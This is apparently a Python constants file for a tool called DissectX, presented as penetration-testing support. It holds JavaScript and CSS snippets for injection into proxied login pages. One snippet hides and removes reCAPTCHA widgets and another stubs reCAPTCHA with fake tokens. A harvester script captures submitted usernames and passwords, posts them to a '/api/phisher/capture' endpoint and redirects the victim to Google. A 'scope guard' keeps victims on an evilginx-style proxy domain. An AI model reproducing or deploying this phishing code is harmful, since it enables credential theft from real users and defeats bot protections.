"""
Project CONSTANTS: Centralized storage for DissectX string templates, patterns, and configurations.
"""

# --- Phishing Instrumentation Snippets ---

TRACKERS_REGEX = r'(recaptcha|analytics|googletagmanager|ruxitagentjs|monstat|metrix|fp|clear\.png|beacon|telemetry)'

CSS_INJECTION = """
<style>
    .g-recaptcha, #recaptcha-container, [src*="recaptcha"], .captcha-v2, .captcha-v3, #rc-anchor-container, .rc-anchor { display: none !important; visibility: hidden !important; pointer-events: none !important; opacity: 0 !important; }
    iframe[src*="recaptcha"], iframe[title*="recaptcha"], .rc-anchor-aria-status { display: none !important; }
</style>
"""

ERROR_SUPPRESSOR = """
<script>
window.onerror = function(msg, url, line) { return true; };
console.error = function() {};
window.grecaptcha = {
    enterprise: { execute: () => Promise.resolve('DISSECTX_STUBBED_TOKEN'), reset: () => {}, ready: (cb) => { if(cb) cb(); }, render: () => 'stub' },
    execute: () => Promise.resolve('DISSECTX_STUBBED_TOKEN'), ready: (cb) => { if(cb) cb(); }, render: () => 'stub', getResponse: () => 'DISSECTX_STUBBED_TOKEN'
};
</script>
"""

HARVESTER_JS = """
<script>
document.addEventListener('DOMContentLoaded', () => {
    setInterval(() => {
        ['.g-recaptcha', '#recaptcha-container', '.captcha-v2', '.captcha-v3', '[id*="offline"]'].forEach(s => {
            document.querySelectorAll(s).forEach(el => el.remove());
        });
    }, 500);

    const forms = document.querySelectorAll('form');
    forms.forEach(form => {
        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const formData = new FormData(form);
            const data = {};
            formData.forEach((value, key) => { data[key.toLowerCase()] = value; });
            const username = data.username || data.user || data.email || data.login || data.userid || "";
            const password = data.password || data.pass || data.pwd || "";
            if (username || password) {
                await fetch('/api/phisher/capture', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ username, password, source: 'DISSECTX_INSTRUMENTED' })
                });
            }
            window.location.href = "https://www.google.com";
        });
    });
});
</script>
"""

SCOPE_GUARD_JS = """
<script>
(function() {
    const originalLocation = window.location.href;
    const proxyDomain = window.location.hostname;
    console.log("[*] DissectX Scope Guard: Active on " + proxyDomain);

    // 1. Intercept Link Clicks
    document.addEventListener('click', (e) => {
        const link = e.target.closest('a');
        if (link && link.href) {
            const url = new URL(link.href);
            // If the link is trying to go to a different domain, force it to stay proxied if possible
            // or at least warn/log. For DissectX MITM, we want to rewrite it to use our proxy domain.
            if (url.hostname !== proxyDomain && !url.hostname.includes('javascript:')) {
                console.log("[!] Scope Guard: Intercepted link to " + url.hostname);
                // Simple strategy: append the target as a path or let evilginx handle it if configured
                // For now, we force the path to stay local to the proxy to trigger evilginx's internal routing
                if (link.pathname.startsWith('/')) {
                     // Link stays on same domain technically but we ensure it doesn't jump to absolute real domain
                }
            }
        }
    }, true);

    // 2. Intercept Form Submissions
    document.addEventListener('submit', (e) => {
        const form = e.target;
        const action = new URL(form.action, window.location.origin);
        if (action.hostname !== proxyDomain) {
            console.log("[!] Scope Guard: Intercepted form submission to " + action.hostname);
            // Evillginx2 handles most of this server-side, but this prevents client-side jumps
        }
    }, true);

    // 3. Hook window.location assignments
    const locationHandler = {
        set(target, prop, value) {
            if (prop === 'href' || prop === 'assign' || prop === 'replace') {
                console.log("[!] Scope Guard: Blocking JS redirect to " + value);
                // Instead of redirecting away, we can try to "proxy" the redirect
                // For now, we just enforce the path on the current proxy domain
                try {
                    const nextUrl = new URL(value, window.location.origin);
                    if (nextUrl.hostname !== proxyDomain) {
                         window.location.pathname = nextUrl.pathname + nextUrl.search;
                         return true;
                    }
                } catch(e) {}
            }
            return Reflect.set(target, prop, value);
        }
    };
    
    // Note: window.location is non-configurable in most browsers, 
    // but some patterns like top.location or self.location can be intercepted.
})();
</script>
"""

# --- Penetration Testing Defaults ---

TOOL_PATHS = [
    "/opt/homebrew/bin/",
    "/usr/local/bin/",
    "/usr/bin/",
    "~/go/bin/"
]

WORDLIST_PATHS = [
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/common.txt",
    "/opt/homebrew/share/wordlists/common.txt"
]

FINDINGS_KEYWORDS = [
    "vuln", "critical", "high", "exploit", "warning", 
    "found", "injectable", "vulnerable", "exposed", "leak"
]

# --- UI Log Levels ---

LOG_LEVEL_INFO = "INFO"
LOG_LEVEL_SUCCESS = "SUCCESS"
LOG_LEVEL_WARNING = "WARNING"
LOG_LEVEL_ERROR = "ERROR"
